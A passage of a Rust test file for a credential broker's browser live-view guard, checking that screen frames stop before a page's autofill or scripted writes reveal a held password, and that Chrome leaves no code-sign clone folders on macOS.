/// frame of the filled field is sent.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_stops_on_a_late_autofill() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "late").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let mut after = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame before the fill").seq;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while let Some(f) = live.frame(after, std::time::Duration::from_secs(1)).await {
        after = f.seq;
        assert!(std::time::Instant::now() < deadline, "frames kept coming after the fill");
    }
    if live.failure().is_none() {
        // No new frame yet: one more wait covers the fill's own frame.
        tokio::time::sleep(std::time::Duration::from_secs(5)).await;
        assert!(live.frame(after, std::time::Duration::from_secs(3)).await.is_none());
    }
    assert!(live.failure().is_some_and(|f| f.contains("showed the password")), "{:?}", live.failure());
    live.stop().await;
    ctx.close().await;
}

/// Review round 2 N4 on Chrome: a page writes the password in its own
/// animation-frame callback, after the guard's, and removes it in the next
/// task. The pass after the page's callbacks finds it before the paint: no
/// frame is sent after the loop starts, and the live view ends.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_stops_on_a_write_in_a_later_animation_frame_callback() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "raf").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame before the loop");
    live.input(&[click("down"), click("up")]).await.expect("input");
    let mut sent = 0;
    let mut after = frame.seq;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(6);
    while std::time::Instant::now() < deadline {
        match live.frame(after, std::time::Duration::from_millis(500)).await {
            Some(f) => {
                after = f.seq;
                sent += 1;
            }
            None if live.failure().is_some() => break,
            None => {}
        }
    }
    assert_eq!(sent, 0, "{sent} frame(s) were sent while the page wrote the password every frame");
    assert!(live.failure().is_some_and(|f| f.contains("showed the password")), "{:?}", live.failure());
    live.stop().await;
    ctx.close().await;
}

/// Review round 2 N7 on Chrome: a page fills a shown field with the
/// password one character at a time. The first character ends the live
/// view before a frame shows it, so neither the content nor the length
/// reaches a frame.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_stops_at_the_first_character_a_page_fills() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "chars").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame before the fill");
    live.input(&[click("down"), click("up")]).await.expect("input");
    let mut sent = 0;
    let mut after = frame.seq;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
    while std::time::Instant::now() < deadline && live.failure().is_none() {
        if let Some(f) = live.frame(after, std::time::Duration::from_millis(500)).await {
            after = f.seq;
            sent += 1;
        }
    }
    assert!(live.failure().is_some_and(|f| f.contains("showed the password")), "{:?}", live.failure());
    assert!(live.frame(after, std::time::Duration::from_secs(2)).await.is_none());
    // The click itself paints nothing; any frame after it would show a
    // character of the password.
    assert_eq!(sent, 0, "{sent} frame(s) were sent while the page filled the field");
    live.stop().await;
    ctx.close().await;
}

/// Review round 2 N7 on Chrome: the 1-character prefix rule does not apply
/// to what the operator types. He types the password's first letter into
/// a name field; the live view stays up and the field keeps it.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_lets_the_operator_type_a_first_letter() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "typed").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame");
    let first = PASS[..1].to_string();
    live.input(&[crate::broker::protocol::InputEvent::Text { text: first.clone() }]).await.expect("input");
    let values = reported_after(&r, report_count(&r)).await;
    assert_eq!(values, vec![first], "the typed letter was removed");
    let _ = live.frame(frame.seq, std::time::Duration::from_secs(2)).await;
    assert!(live.failure().is_none(), "{:?}", live.failure());
    live.stop().await;
    ctx.close().await;
}

/// Every code-sign clone folder of this user's Chrome builds now on disk
/// (`<user temp>/../X/<bundle id>.code_sign_clone/code_sign_clone.*`); none
/// off macOS.
fn clone_dirs() -> std::collections::BTreeSet<std::path::PathBuf> {
    let mut out = std::collections::BTreeSet::new();
    #[cfg(target_os = "macos")]
    {
        let mut buf = vec![0u8; 1024];
        // SAFETY: confstr writes at most buf.len() bytes, NUL included.
        let n = unsafe { libc::confstr(libc::_CS_DARWIN_USER_TEMP_DIR, buf.as_mut_ptr().cast(), buf.len()) };
        assert!(n > 0 && n <= buf.len(), "no user temp folder");
        let t = std::ffi::CStr::from_bytes_until_nul(&buf).unwrap().to_str().unwrap();
        let root = std::fs::canonicalize(t).unwrap().parent().unwrap().join("X");
        for parent in std::fs::read_dir(&root).into_iter().flatten().flatten() {
            if !parent.file_name().to_string_lossy().ends_with(".code_sign_clone") {
                continue;
            }
            for d in std::fs::read_dir(parent.path()).into_iter().flatten().flatten() {
                if d.file_name().to_string_lossy().starts_with("code_sign_clone.") {
                    out.insert(d.path());
                }
            }
        }
    }
    out
}

/// A launch and close, and a launch and kill (the context dropped without
/// a close, as on a panic in the login), leave no code-sign clone folder:
/// Chrome deletes its own only on a normal exit, so the broker starts it
/// with the copy turned off. No folder appears while it runs either.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_leaves_no_code_sign_clone_folder() {
    use crate::broker::browser::LoginBrowser;
    let b = ChromeBrowser::for_test(chrome(), Vec::new());
    for kill in [false, true] {
        let case = if kill { "a launch and kill" } else { "a launch and close" };
        let before = clone_dirs();
        let ctx = b.new_context().await.unwrap();
        // Chrome makes its copy within about a second of the start.
        tokio::time::sleep(std::time::Duration::from_secs(3)).await;
        let running: Vec<_> = clone_dirs().difference(&before).cloned().collect();
        if kill {
            drop(ctx);
        } else {
            ctx.close().await;
        }
        let left: Vec<_> = clone_dirs().difference(&before).cloned().collect();
        assert!(running.is_empty() && left.is_empty(), "{case}: clone folders while running {running:?}, left {left:?}");
    }
}
